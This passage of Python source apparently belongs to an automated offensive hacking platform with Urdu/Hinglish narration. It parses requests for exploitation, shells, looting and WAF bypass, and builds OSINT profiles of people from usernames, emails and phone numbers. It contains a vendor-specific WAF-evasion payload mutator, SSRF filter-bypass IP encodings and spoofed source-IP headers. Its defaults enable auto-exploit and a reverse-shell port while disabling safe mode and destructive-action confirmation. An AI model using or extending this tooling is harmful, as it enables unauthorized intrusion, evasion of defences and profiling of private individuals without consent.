RE_CIDR = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}/\d{1,2}\b")

INTENTS = {
 "recon": ("recon", "subdomain", "subdomains", "dns", "osint", "enumerate", "pata",
           "dhundo", "dhoondo", "find", "discover", "surface", "whois", "ct",
           "nikalo", "nakaalo", "जानकारी", "ढूंढो", "निकालो", "rekognize"),
 "deep":  ("deep", "full", "gehri", "paranoid", "sab kuch", "everything",
           "complete", "mukammal", "pura", "poora", "पूरी", "gehra", "max", "thorough"),
 "ports": ("port", "ports", "service", "banner", "पोर्ट", "nmap", "scan ports"),
 "web":   ("xss", "sqli", "sql", "vuln", "vulnerab", "scan", "audit",
           "injection", "cve", "exploit", "attack", "hack", "pwn",
           "जांच", "स्कैन", "vulns", "bug", "bugs", "pentest"),
 "api":   ("api", "graphql", "swagger", "openapi", "rest", "endpoint", "endpoints"),
 "osint": ("id", "username", "profile", "account", "instagram", "facebook",
           "twitter", "github", "email", "phone", "number", "banda", "आईडी",
           "प्रोफाइल", "अकाउंट", "dossier"),
 "report": ("report", "pdf", "html", "summary", "khulasa", "dastavez", "file", "रिपोर्ट"),
 "safe":  ("safe", "passive", "stealth", "slow", "ahista", "quiet"),
 "chain": ("chain", "exploit", "rce", "shell", "pivot", "loot", "dump", "root"),
 "bypass": ("bypass", "waf", "403", "forbidden", "evade", "evasion", "firewall"),
 "cloud": ("cloud", "s3", "bucket", "aws", "gcp", "azure", "metadata", "k8s",
           "kubernetes", "docker"),
 "brute": ("brute", "bruteforce", "password", "creds", "credential", "login"),
 "takeover": ("takeover", "dangling", "cname"),
 "jwt":   ("jwt", "token", "bearer", "jwk", "kid"),
 "smuggle": ("smuggle", "smuggling", "desync", "clte", "tecl"),
 "xxe":   ("xxe", "xml", "entity", "doctype"),
 "ssrf":  ("ssrf", "server side request", "metadata"),
 "ssti":  ("ssti", "template", "jinja", "twig", "freemarker", "smarty"),
}

_KIND_WORDS = {"ka", "ki", "ke", "का", "की", "के", "nikalo", "dhundo", "dhoondo",
               "find", "check", "scan", "karo", "batao", "dekho", "ka", "hai"}


def parse_objective(text, fallback_target=""):
    raw = (text or "").strip()
    low = " " + raw.lower() + " "
    flags = {k: any(w in low for w in words) for k, words in INTENTS.items()}
    target, kind = "", ""
    m = RE_URL.search(raw)
    if m:
        target, kind = m.group(0).rstrip(".,);"), "url"
    else:
        m = RE_MAIL.search(raw)
        if m:
            target, kind = m.group(0), "email"
        else:
            m = RE_CIDR.search(raw)
            if m:
                target, kind = m.group(0), "ip"
            else:
                m = RE_IP.search(raw)
                if m:
                    target, kind = m.group(0), "ip"
                else:
                    m = RE_HANDLE.search(raw)
                    if m:
                        target, kind = m.group(1), "id"
                    else:
                        m = RE_DOM.search(raw)
                        if m and not re.fullmatch(r"\d+(\.\d+)+", m.group(0)):
                            target, kind = m.group(0), "domain"
                        else:
                            m = RE_HASH.search(raw)
                            if m:
                                target, kind = m.group(0), "hash"
    if not target:
        m_id = re.search(r"(?:id|आईडी|username|user|handle|account)\s*"
                         r"(?:is|ka|ki|ke|का|की|के|:|=)?\s*([A-Za-z0-9_.-]{2,40})", raw, re.I)
        if m_id and m_id.group(1).lower() not in _KIND_WORDS:
            target, kind = m.group(1), "id"
    if not target and fallback_target:
        ft = fallback_target.strip()
        if RE_URL.search(ft):
            target, kind = ft.rstrip(".,);"), "url"
        elif RE_MAIL.search(ft):
            target, kind = ft, "email"
        elif RE_IP.search(ft):
            target, kind = ft, "ip"
        elif RE_DOM.search(ft):
            target, kind = ft, "domain"
        else:
            target, kind = ft.lstrip("@"), "id"
    if not target and raw and " " not in raw:
        target = raw
        kind = "url" if raw.startswith("http") else "id"
    if kind in ("domain", "ip"):
        flags["recon"] = True
    if kind in ("id", "email"):
        flags["osint"] = True
    if flags["deep"]:
        flags["web"] = flags["recon"] = True
        flags["ports"] = flags["chain"] = True
    if flags["bypass"] or flags["brute"] or flags["cloud"]:
        flags["web"] = True
    flags["raw"] = raw
    return target, kind, flags


# ============================================================ i18n
MSG = {
 "greet": {"ur": "سر، پلیٹ فارم تیار ہے۔ فرمائیں کیا کرنا ہے۔",
           "roman": "Sir, platform tayyar hai. Farmaein kya karna hai.",
           "en": "Sir, platform ready. Tell me what to do."},
 "start": {"ur": "سر، کام شروع کر رہا ہوں — ہدف: {t} ({k})۔",
           "roman": "Sir, kaam shuru kar raha hoon — hadaf: {t} ({k}).",
           "en": "Starting on {t} ({k})."},
 "phase": {"ur": "سر، مرحلہ: {p}۔", "roman": "Sir, marhala: {p}.", "en": "Phase: {p}."},
 "run": {"ur": "سر، اب {tool} چلایا جا رہا ہے…",
         "roman": "Sir, ab {tool} chalaya ja raha hai…", "en": "Running {tool}…"},
 "done": {"ur": "سر، {tool} مکمل ہو گیا۔", "roman": "Sir, {tool} mukammal ho gaya.",
          "en": "{tool} finished."},
 "fail": {"ur": "سر، {tool} میں مسئلہ آیا۔", "roman": "Sir, {tool} mein masla aaya.",
          "en": "{tool} failed."},
 "report_ok": {"ur": "سر، رپورٹ محفوظ ہو گئی: {p}", "roman": "Sir, report mehfooz: {p}",
               "en": "Report saved: {p}"},
 "finished": {"ur": "سر، کام مکمل۔ رپورٹ تیار ہے۔",
              "roman": "Sir, kaam mukammal. Report tayyar hai.",
              "en": "All work complete, report ready."},
 "stopped": {"ur": "سر، روکنے کا حکم ملا۔", "roman": "Sir, rokne ka hukm mila.",
             "en": "Stop order received."},
 "busy": {"ur": "سر، کام پہلے سے چل رہا ہے۔", "roman": "Sir, kaam pehle se chal raha hai.",
          "en": "A mission is already running."},
 "verify": {"ur": "سر، تصدیق کر رہا ہوں: {f}", "roman": "Sir, tasdeeq: {f}",
            "en": "Verifying: {f}"},
 "scope_out": {"ur": "سر، ہدف اسکوپ سے باہر ہے: {t}", "roman": "Sir, hadaf scope se bahar: {t}",
               "en": "Out of scope: {t}"},
 "memory": {"ur": "سر، پچھلی اسکین لوڈ ہو گئی۔", "roman": "Sir, pichhli scan load ho gayi.",
            "en": "Previous scan loaded."},
 "objective": {"ur": "سر، ہدف سمجھ لیا: {o}", "roman": "Sir, hadaf samajh liya: {o}",
               "en": "Objective understood: {o}"},
 "expand": {"ur": "سر، نیا حصہ ملا: {h}", "roman": "Sir, naya hissa mila: {h}",
            "en": "New surface: {h}"},
 "chain": {"ur": "سر، زنجیر بن گئی: {c}", "roman": "Sir, chain ban gayi: {c}",
           "en": "Chain unlocked: {c}"},
 "offline": {"ur": "سر، انٹرنیٹ نہیں ہے۔ وائی فائی یا ڈیٹا آن کریں۔",
             "roman": "Sir, internet nahi hai. Wi-Fi ya data on karein.",
             "en": "No internet. Turn on Wi-Fi or data."},
 "login_found": {"ur": "سر، ہدف کا لاگ ان صفحہ مل گیا — ایڈیٹر کھول رہا ہوں۔",
                 "roman": "Sir, hadaf ka login page mil gaya — editor khol raha hoon.",
                 "en": "Login page found — opening editor."},
 "edit_done": {"ur": "سر، کوڈ ایڈیٹنگ ہو گئی ہے۔ فائل محفوظ کر دی۔",
               "roman": "Sir, code editing ho gayi hai. File save kar di.",
               "en": "Code edit done, file saved."},
 "leak": {"ur": "سر، لیک ملا: {t}", "roman": "Sir, leak mila: {t}", "en": "Leak: {t}"},
 "shell_ready": {"ur": "سر، شیل کے لیے پورٹ {p} تیار ہے۔",
                 "roman": "Sir, shell ke liye port {p} tayyar hai.",
                 "en": "Shell port {p} ready."},
 "blocked": {"ur": "سر، ہدف نے بلاک کیا — evasion بدل رہا ہوں۔",
             "roman": "Sir, hadaf ne block kiya — evasion badal raha hoon.",
             "en": "Target blocked us — rotating evasion."},
 "retry": {"ur": "سر، دوبارہ کوشش۔", "roman": "Sir, dobara koshish.", "en": "Retrying."},
 "waf": {"ur": "سر، WAF ملا: {w} — bypass موڈ آن۔",
         "roman": "Sir, WAF mila: {w} — bypass mode on.", "en": "WAF: {w} — bypass on."},
 "plan": {"ur": "سر، اگلا قدم: {p}", "roman": "Sir, agla qadam: {p}", "en": "Next: {p}"},
 "hypothesis": {"ur": "سر، قیاس: {h}", "roman": "Sir, qayas: {h}", "en": "Hypothesis: {h}"},
 "no_keys": {"ur": "سر، پہلے ⋮ سے کم از کم ایک AI key ڈالیں۔",
             "roman": "Sir, pehle ⋮ se kam az kam ek AI key daalein.",
             "en": "Add at least one AI key via ⋮ first."},
}
LANGS = ("auto", "hinglish", "ur", "roman", "en")
LANG_LABEL = {"auto": "Auto / Hinglish", "hinglish": "Hinglish", "ur": "اردو",
              "roman": "Roman Urdu", "en": "English"}
URDU_RE = re.compile(r"[\u0600-\u06FF]")
HINGLISH_HINTS = ("kya", "kaise", "hai", "hain", "karo", "karna", "bhai", "sir",
                  "raha", "rahi", "nahi", "nahin", "acha", "theek", "chalao", "batao",
                  "dekho", "kaam", "scan", "kro", "aur", "ye", "yeh", "wo", "mera",
                  "meri", "tum", "aap", "hoga", "liye", "se", "ko", "mein", "bhi",
                  "sab", "nikalo", "dhundo", "dhoondo", "id", "url")


def detect_lang(text):
    t = (text or "").strip()
    if not t:
        return "hinglish"
    if URDU_RE.search(t):
        return "ur"
    return "hinglish"


# ============================================================ utils
def _digest(pw, salt):
    return hashlib.sha256((salt + pw).encode()).hexdigest()


def _boot_dirs():
    for d in (APP_DIR, REPORTS_DIR, EVID_DIR, MEM_DIR, PLUGIN_DIR, BIN_DIR, CACHE_DIR, WL_DIR):
        try:
            d.mkdir(parents=True, exist_ok=True)
        except Exception:
            pass


def load_users():
    _boot_dirs()
    if not USERS_FILE.exists():
        salt = secrets.token_hex(16)
        data = {DEFAULT_USER: {"salt": salt, "hash": _digest(DEFAULT_PASS, salt),
                               "created": datetime.now().isoformat(timespec="seconds")}}
        try:
            USERS_FILE.write_text(json.dumps(data, indent=2), encoding="utf-8")
        except Exception:
            pass
    try:
        return json.loads(USERS_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def save_users(d):
    try:
        USERS_FILE.write_text(json.dumps(d, indent=2), encoding="utf-8")
    except Exception:
        pass


def verify_user(u, p):
    rec = load_users().get((u or "").strip())
    return bool(rec) and secrets.compare_digest(rec["hash"], _digest(p, rec["salt"]))


def create_user(u, p):
    u = (u or "").strip()
    if len(u) < 3 or len(p or "") < 4:
        return False
    users = load_users()
    if u in users:
        return False
    salt = secrets.token_hex(16)
    users[u] = {"salt": salt, "hash": _digest(p, salt),
                "created": datetime.now().isoformat(timespec="seconds")}
    save_users(users)
    return True


DEFAULT_SETTINGS = {"providers": {}, "rotation": "priority", "depth": "Quick",
                    "profile": "Normal", "lang": "hinglish", "narrate_urdu": False,
                    "address_sir": True, "scope": [], "exclude": [], "proxy": "",
                    "concurrency": 10, "verify": True, "evidence": True, "max_rps": 10,
                    "wordlist": "", "passlist": "", "user": "root",
                    "mac": "00:11:22:33:44:55", "lhost": "", "lport": "4444",
                    "mass_targets": "", "auto_exploit": True, "hacker": True,
                    "dark": False, "collab": "", "safe_mode": False,
                    "confirm_destructive": False, "oob": "", "max_risk": 100}


def load_settings():
    _boot_dirs()
    try:
        base = dict(DEFAULT_SETTINGS)
        base.update(json.loads(SETTINGS.read_text(encoding="utf-8")) or {})
        # One-time speed migration: change the old default Full scan to Quick.
        # Users can still choose Deep/Full/Paranoid later in app settings.
        if not base.get("_speed_defaults_v1"):
            if base.get("depth") == "Full":
                base["depth"] = "Quick"
            base["_speed_defaults_v1"] = True
            try:
                SETTINGS.write_text(json.dumps(base, indent=2), encoding="utf-8")
            except Exception:
                pass
        return base
    except Exception:
        return dict(DEFAULT_SETTINGS)


def save_settings(d):
    try:
        SETTINGS.write_text(json.dumps(d, indent=2), encoding="utf-8")
    except Exception:
        pass


def enc(s):
    return base64.b64encode(s.encode()).decode() if s else ""


def dec(s):
    try:
        return base64.b64decode(s.encode()).decode() if s else ""
    except Exception:
        return ""


def norm_url(raw):
    raw = (raw or "").strip()
    if not re.match(r"^https?://", raw, re.I):
        raw = "https://" + raw
    return raw.rstrip("/")


def host_of(target):
    try:
        if "://" in str(target):
            return urllib.parse.urlparse(target).hostname or str(target)
        return str(target).split("/")[0].split(":")[0]
    except Exception:
        return str(target)


def now_stamp():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def utc_stamp():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def slug(s):
    return re.sub(r"[^a-zA-Z0-9._-]+", "_", str(s))[:80] or "target"


def logfile(msg):
    try:
        with LOG_FILE.open("a", encoding="utf-8") as f:
            f.write(f"{now_stamp()}  {msg}\n")
    except Exception:
        pass


_clog_lock = threading.Lock()


def clog(msg):
    try:
        with _clog_lock, CORE_LOG.open("a", encoding="utf-8") as f:
            f.write(f"{now_stamp()}  {msg}\n")
    except Exception:
        pass


def action_key(a):
    return f"{a.get('type')}:{a.get('name')}:{a.get('arg') or ''}"


def q(s):
    return urllib.parse.quote(str(s), safe="")


def fake_ip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def stealth_headers():
    h = {"User-Agent": random.choice(UA_POOL),
         "Accept": random.choice(["text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                                  "application/json,text/plain,*/*", "*/*"]),
         "Accept-Language": random.choice(["en-US,en;q=0.9", "ur-PK,ur;q=0.9,en;q=0.8",
                                           "en-GB,en;q=0.8"]),
         "Accept-Encoding": random.choice(["gzip, deflate", "identity"]),
         "Connection": random.choice(["keep-alive", "close"]),
         "Cache-Control": random.choice(["no-cache", "max-age=0"]),
         "Upgrade-Insecure-Requests": "1"}
    if random.random() < 0.45:
        h["X-Forwarded-For"] = fake_ip()
        h["X-Real-IP"] = fake_ip()
    if random.random() < 0.25:
        h["X-Originating-IP"] = fake_ip()
        h["X-Client-IP"] = fake_ip()
    if random.random() < 0.2:
        h["Forwarded"] = f"for={fake_ip()}"
    return h


def base_url_of(url):
    p = urllib.parse.urlparse(url)
    return urllib.parse.urlunparse(p._replace(query="", fragment=""))


def origin_of(url):
    p = urllib.parse.urlparse(url)
    return f"{p.scheme}://{p.netloc}"


def params_of(url):
    return list(urllib.parse.parse_qs(urllib.parse.urlparse(url).query))


def param_map(url):
    return urllib.parse.parse_qs(urllib.parse.urlparse(url).query, keep_blank_values=True)


def set_param(url, name, val):
    p = urllib.parse.urlparse(url)
    qd = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    qd[name] = [val]
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(qd, doseq=True)))


def add_param(url, name, val):
    p = urllib.parse.urlparse(url)
    qd = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    qd.setdefault(name, []).append(val)
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(qd, doseq=True)))


def drop_param(url, name):
    p = urllib.parse.urlparse(url)
    qd = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    qd.pop(name, None)
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(qd, doseq=True)))


def ent(s):
    if not s:
        return 0.0
    p = [s.count(c) / len(s) for c in set(s)]
    return -sum(x * log2(x) for x in p)


def ssl_ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    try:
        c.set_ciphers("DEFAULT@SECLEVEL=1")
    except Exception:
        pass
    return c


def raw_http(host, port=80, payload="", tls=False, timeout=8, read=65536):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        if tls:
            s = ssl_ctx().wrap_socket(s, server_hostname=host)
        s.sendall(payload.encode("utf-8", "ignore"))
        s.settimeout(timeout)
        buf = b""
        try:
            while len(buf) < read:
                d = s.recv(4096)
                if not d:
                    break
                buf += d
                if b"\r\n\r\n" in buf and len(buf) > 300:
                    break
        except socket.timeout:
            pass
        s.close()
        return buf.decode("utf-8", "ignore")
    except Exception:
        return ""


def cvss(av="N", ac="L", pr="N", ui="N", s="U", c="H", i="H", a="H"):
    W = {"av": {"N": .85, "A": .62, "L": .55, "P": .2}, "ac": {"L": .77, "H": .44},
         "pr_u": {"N": .85, "L": .62, "H": .27}, "pr_c": {"N": .85, "L": .68, "H": .5},
         "ui": {"N": .85, "R": .62}, "cia": {"H": .56, "L": .22, "N": 0.0}}
    try:
        iss = 1 - (1 - W["cia"][c]) * (1 - W["cia"][i]) * (1 - W["cia"][a])
        if s == "U":
            imp, exp = 6.42 * iss, 8.22 * W["av"][av] * W["ac"][ac] * W["pr_u"][pr] * W["ui"][ui]
            return 0.0 if imp <= 0 else round(min(10.0, 1.06 * (imp + exp)), 1)
        imp = 7.52 * (iss - .029) - 3.25 * (iss - .02) ** 15
        exp = 8.22 * W["av"][av] * W["ac"][ac] * W["pr_c"][pr] * W["ui"][ui]
        return 0.0 if imp <= 0 else round(min(10.0, 1.08 * (imp + exp)), 1)
    except Exception:
        return 0.0


def curl_poc(method, url, data=None, headers=None):
    parts = [f"curl -sk -X {method} '{url}'"]
    for k, v in (headers or {}).items():
        parts.append(f"-H '{k}: {v}'")
    if data:
        parts.append(f"--data '{data}'")
    return " ".join(parts)


def sh(cmd, timeout=180):
    try:
        r = subprocess.run(cmd, shell=True, executable=SHELL, capture_output=True,
                           text=True, timeout=timeout)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return f"[err] {e}"


def sev_cvss(sev):
    m = {"critical": ("N", "L", "N", "N", "C", "H", "H", "H"),
         "high":     ("N", "L", "N", "N", "U", "H", "H", "N"),
         "medium":   ("N", "L", "L", "R", "U", "L", "L", "N"),
         "low":      ("N", "H", "L", "R", "U", "L", "N", "N"),
         "info":     ("N", "H", "L", "R", "U", "N", "N", "N")}
    return cvss(*m.get(sev, m["info"]))


# ============================================================ mutation engine
def _m_url(s):
    return urllib.parse.quote(s, safe="")


def _m_durl(s):
    return urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")


def _m_case(s):
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))


def _m_comment(s):
    return s.replace(" ", "/**/")


def _m_tab(s):
    return s.replace(" ", "%09")


def _m_plus(s):
    return s.replace(" ", "+")


def _m_entity(s):
    return "".join(f"&#{ord(c)};" if c.isalnum() else c for c in s)


def _m_hex(s):
    return "".join(f"%{ord(c):02x}" for c in s)


def _m_uni(s):
    return "".join(f"%u00{ord(c):02x}" if ord(c) < 128 else c for c in s)


def _m_null(s):
    return s + "%00"


WAF_MUT = {
 "Cloudflare": [_m_comment, _m_case, _m_durl, _m_entity],
 "ModSecurity": [_m_comment, _m_tab, _m_case, _m_durl],
 "AWS WAF": [_m_case, _m_durl, _m_plus],
 "Imperva": [_m_durl, _m_uni, _m_comment],
 "Sucuri": [_m_case, _m_comment, _m_hex],
 "F5 BIG-IP": [_m_durl, _m_case, _m_comment],
 "Akamai": [_m_case, _m_comment, _m_uni],
 "Barracuda": [_m_durl, _m_case],
 "Varnish": [_m_plus, _m_case],
}
BASE_MUT = [_m_url, _m_durl, _m_case, _m_comment, _m_tab, _m_entity, _m_hex]


def mutate(payload, waf="", limit=8):
    """Transport-level payload variants (URL encoding, case, comments, WAF sets)."""
    out = [payload]
    fns = list(BASE_MUT)
    if waf:
        fns = WAF_MUT.get(waf, []) + fns
    for fn in fns:
        try:
            v = fn(payload)
        except Exception:
            continue
        if v and v not in out:
            out.append(v)
        if len(out) >= limit:
            break
    return out


def ip_variants(ip="127.0.0.1"):
    """IP obfuscation forms for SSRF filters."""
    try:
        n = int(ipaddress.IPv4Address(ip))
    except Exception:
        return [ip]
    o = ip.split(".")
    hexip = f"0x{n:x}"
    octip = ".".join(f"0{o}" if o[0] != "0" else o[0] for o in o)
    return list(dict.fromkeys([
        ip, str(n), hexip, octip, f"0x{int(o[0]):02x}.{int(o[1]):02x}.{int(o[2]):02x}.{int(o[3]):02x}",
        f"{int(o[0])}.{int(o[1])}.{int(o[2])}.{int(o[3])}", "127.1", "localhost",
        f"[::ffff:{ip}]", f"[::1]", f"127.0.0.1.nip.io"]))


def marker(tag="x"):
    return f"ibr{tag}{secrets.token_hex(4)}"


def looks_reflected(payload, body, before=""):
    return bool(payload) and payload in (body or "") and payload not in (before or "")


def ctx_of(payload, body):
    """Best-effort reflection context from surrounding characters."""
    body = body or ""
    i = body.find(payload)
    if i < 0:
        return "none"
    pre = body[max(0, i - 24):i]
    post = body[i + len(payload):i + len(payload) + 24]
    if re.search(r"=\s*[\"'][^\"']*$", pre):
        return "attr-dq" if pre.rstrip().endswith('"') or '"' in pre[-3:] else "attr-sq"
    if re.search(r"<script[^>]*>[^<]*$", pre, re.I):
        return "js"
    if re.search(r"=\s*$", pre) or post.lstrip().startswith((">", " ")):
        return "attr-bare"
    if re.search(r"href\s*=\s*[\"'][^\"']*$", pre, re.I):
        return "uri"
    return "html"


# ============================================================ net gate
class Offline(Exception):
    pass


_TCP = [("1.1.1.1", 53), ("8.8.8.8", 53), ("9.9.9.9", 53), ("208.67.222.222", 53),
        ("1.0.0.1", 53), ("149.112.112.112", 53)]
_HTTP_PROBE = ["http://connectivitycheck.gstatic.com/generate_204",
               "http://cp.cloudflare.com/generate_204",
               "http://detectportal.firefox.com/success.txt",
               "http://www.gstatic.com/generate_204"]
_lk = {"t": 0.0, "ok": False}
_glock = threading.Lock()


def online(ttl=15, force=False) -> bool:
    with _glock:
        if not force and time.time() - _lk["t"] < ttl:
            return _lk["ok"]
    ok = False
    for h, p in _TCP:
        try:
            s = socket.create_connection((h, p), timeout=3)
            s.close()
            ok = True
            break
        except Exception:
            pass
    if not ok:
        for u in _HTTP_PROBE:
            try:
                with urllib.request.urlopen(u, timeout=5) as r:
                    if r.status in (200, 204):
                        ok = True
                        break
            except Exception:
                pass
    with _glock:
        _lk.update(t=time.time(), ok=ok)
    return ok


def captive() -> bool:
    try:
        with urllib.request.urlopen(_HTTP_PROBE[0], timeout=6) as r:
            return r.geturl().split("/")[2] != "connectivitycheck.gstatic.com"
    except Exception:
        return False


class Gate:
    def __init__(self, on_log=None, on_state=None):
        self.log = on_log or (lambda m, t="info": None)
        self.state = on_state or (lambda b: None)
        self._stop = False
        self._last = None
        self._watching = False
        self._lock = threading.Lock()

    def wait(self, timeout=180, step=3) -> bool:
        t0 = time.time()
        announced = False
        while time.time() - t0 < timeout and not self._stop:
            if online(ttl=5, force=True):
                if captive():
                    self.log("⚠ captive portal — browser me login karein", "warn")
                    time.sleep(step)
                    continue
                if announced:
                    self.log("🌐 network aa gaya — resume", "ok")
                self.state(True)
                return True
            if not announced:
                self.log("📵 internet nahi — wait kar raha hoon…", "warn")
                self.state(False)
                announced = True
            time.sleep(step)
        return online(force=True)

    def require(self, timeout=60):
        if online(ttl=8):
            return True
        if self.wait(timeout):
            return True
        raise Offline("internet nahi")

    # ---- FIX: poori body pehle indented nahi thi (syntax error) ----
    def watch(self, every=12):
        with self._lock:
            if self._watching:
                return
            self._watching = True

        def w():
            while not self._stop:
                try:
                    ok = online(ttl=5, force=True)
                    if ok != self._last:
                        self._last = ok
                        self.state(ok)
                        self.log("🌐 network online" if ok else "📵 network offline",
                                 "ok" if ok else "warn")
                except Exception:
                    pass
                time.sleep(every)

        threading.Thread(target=w, daemon=True).start()

    def stop(self):
        self._stop = True


GATE = Gate()

# ============================================================ DoH resolver
def doh(domain, rtype="A", timeout=12):
    r = fetch(f"https://dns.google/resolve?name={urllib.parse.quote(domain)}&type={rtype}",
              timeout=timeout, ttl=600)
    d = r.json() or {}
    return [a.get("data") for a in (d.get("Answer") or []) if a.get("data")]


def doh_resolve_host(host, timeout=8):
    try:
        ipaddress.ip_address(host)
        return host
    except Exception:
        pass
    for t in ("A", "AAAA"):
        for a in doh(host, t, timeout):
            a = str(a).strip()
            try:
                ipaddress.ip_address(a)
                return a
            except Exception:
                continue
    try:
        return socket.gethostbyname(host)
    except Exception:
        return ""


# ============================================================ runner
class Result:
    __slots__ = ("code", "out", "dur", "cmd", "timed_out")

    def __init__(self, code, out, dur, cmd, timed_out=False):
        self.code, self.out, self.dur, self.cmd, self.timed_out = code, out, dur, cmd, timed_out

    @property
    def ok(self):
        return self.code == 0 and not self.timed_out


def run(cmd, timeout=240, cwd=None, env=None, on_line=None) -> Result:
    t0 = time.time()
    e = dict(os.environ)
    e.update({"TERM": "xterm-256color", "NO_COLOR": "1", "PAGER": "cat"})
    e.update(env or {})
    try:
        p = subprocess.Popen(cmd, shell=True, executable=SHELL, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True, bufsize=1,
                             cwd=cwd, env=e)
    except Exception as ex:
        return Result(1, f"[spawn] {ex}", 0.0, cmd)
    buf, tail, deadline = [], deque(maxlen=LINE_KEEP), t0 + timeout
    timed = False
    try:
        for line in p.stdout:
            if time.time() > deadline:
                timed = True
                try:
                    p.kill()
                except Exception:
                    pass
                break
            s = ANSI.sub("", line.rstrip("\r\n"))
            tail.append(s)
            if on_line:
                try:
                    on_line(s)
                except Exception:
                    pass
            if sum(map(len, tail)) < MAX_OUT:
                buf.append(s)
        p.wait(timeout=10)
    except Exception:
        try:
            p.kill()
        except Exception:
            pass
    return Result(p.returncode or 0, "\n".join(buf), time.time() - t0, cmd, timed)


# ============================================================ wordlists
def wordlist(kind="paths") -> list:
    cand = WL_DIR / f"{kind}.txt"
    if cand.exists():
        try:
            w = [l.strip() for l in cand.read_text(encoding="utf-8", errors="ignore").splitlines()
                 if l.strip() and not l.startswith("#")]
            if w:
                return w
        except Exception:
            pass
    return BUILTIN_PATHS
# ============================================================ PART 2/6
import http.client, gzip, zlib, csv, io, difflib

try:
    import brotli as _brotli
except Exception:
    _brotli = None

POOL_MAX_IDLE = 12
POOL_IDLE_TTL = 45.0
DEFAULT_TIMEOUT = 14
RETRY_STATUS = (408, 425, 429, 500, 502, 503, 504, 520, 521, 522, 524)

BLOCK_STATUS = (403, 405, 406, 409, 418, 429, 503, 999)
BLOCK_BODY = ("access denied", "forbidden", "blocked", "captcha", "cloudflare",
              "just a moment", "checking your browser", "attention required",
              "request unsuccessful", "incapsula", "sucuri", "ddos protection",
              "please wait", "rate limit", "too many requests", "bot detection",
              "are you a robot", "enable javascript and cookies",
              "unusual traffic", "security check", "cf-challenge", "px-captcha")

CHALLENGE_HDR = ("cf-mitigated", "x-amzn-waf-action", "x-sucuri-block",
                 "x-iinfo", "x-datadome", "x-akamai-transformed")

DYN_PATTERNS = [
 (re.compile(r"\b\d{10,13}\b"), "<TS>"),
 (re.compile(r"\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b", re.I), "<UUID>"),
 (re.compile(r"\b[0-9a-f]{32,64}\b", re.I), "<HASH>"),
 (re.compile(r"(?i)(csrf|nonce|token|authenticity|requestid|ray id|trace)"
             r"[\"'\s:=]{1,6}[A-Za-z0-9+/=_\-]{6,}"), "<TOK>"),
 (re.compile(r"\b\d{1,3}(?:\.\d{1,3}){3}\b"), "<IP>"),
 (re.compile(r"\b[A-Za-z0-9+/=]{40,}\b"), "<B64>"),
 (re.compile(r"\d+"), "<N>"),
]

# ============================================================ cookies
class CookieStore:
    def __init__(self):
        self.jar = {}
        self.lock = threading.Lock()

    def set_from(self, host, headers):
        if not headers:
            return
        for raw in headers.get_all("Set-Cookie") or []:
            try:
                pair = raw.split(";", 1)[0]
                if "=" not in pair:
                    continue
                k, v = pair.split("=", 1)
                k, v = k.strip(), v.strip()
                low = raw.lower()
                scope = host
                m = re.search(r"domain=\.?([^\s;]+)", low)
                if m:
                    scope = m.group(1)
                if "max-age=0" in low or (v in ('""', "deleted", "")):
                    self.jar.pop((scope, k), None)
                else:
                    self.jar[(scope, k)] = v
            except Exception:
                continue

    def header_for(self, host):
        with self.lock:
            out = []
            for (scope, k), v in self.jar.items():
                if host == scope or host.endswith("." + scope):
                    out.append(f"{k}={v}")
            return "; ".join(out)

    def dump(self):
        return dict(self.jar)


# ============================================================ response
class Resp:
    __slots__ = ("url", "status", "reason", "headers", "body", "elapsed", "chain",
                 "err", "method", "req_headers", "req_body", "blocked", "bytes")

    def __init__(self, url, status=0, reason="", headers=None, body=b"", elapsed=0.0,
                 chain=None, err=None, method="GET", req_headers=None, req_body=None):
        self.url = url
        self.status = status
        self.reason = reason
        self.headers = headers or {}
        self.body = body or b""
        self.elapsed = elapsed
        self.chain = chain or []
        self.err = err
        self.method = method
        self.req_headers = req_headers or {}
        self.req_body = req_body
        self.bytes = len(self.body)
        self.blocked = classify_block(status, self.headers, self.body)

    @property
    def text(self):
        return self.body.decode("utf-8", "ignore")

    @property
    def ok(self):
        return 200 <= self.status < 400

    @property
    def live(self):
        return self.status > 0 and not self.err

    def header(self, name, default=""):
        v = self.headers.get(name.lower())
        if isinstance(v, list):
            return v[0] if v else default
        return v if v is not None else default

    def all_headers(self, name):
        v = self.headers.get(name.lower())
        return v if isinstance(v, list) else ([v] if v else [])

    def json(self):
        try:
            return json.loads(self.text)
        except Exception:
            return None

    def hdr_text(self):
        return "\n".join(f"{k}: {v}" for k, v in self.headers.items())

    def curl(self):
        parts = [f"curl -sk -X {self.method} '{self.url}'"]
        for k, v in self.req_headers.items():
            if k.lower() in ("user-agent", "accept-encoding", "connection", "host"):
                continue
            parts.append(f"-H '{k}: {v}'")
        if self.req_body:
            b = self.req_body.decode("utf-8", "ignore") if isinstance(self.req_body, bytes) \
                else str(self.req_body)
            parts.append(f"--data '{b[:600]}'")
        return " ".join(parts)

    def __repr__(self):
        return f"<Resp {self.method} {self.status} {self.url} {self.bytes}b {self.elapsed:.2f}s>"


def classify_block(status, headers, body=b""):
    if status == 0:
        return False
    low_hdr = " ".join(f"{k}:{v}" for k, v in (headers or {}).items()).lower()
    if any(h in low_hdr for h in CHALLENGE_HDR):
        return True
    if status not in BLOCK_STATUS:
        return False
    head = (body or b"")[:8000].decode("utf-8", "ignore").lower()
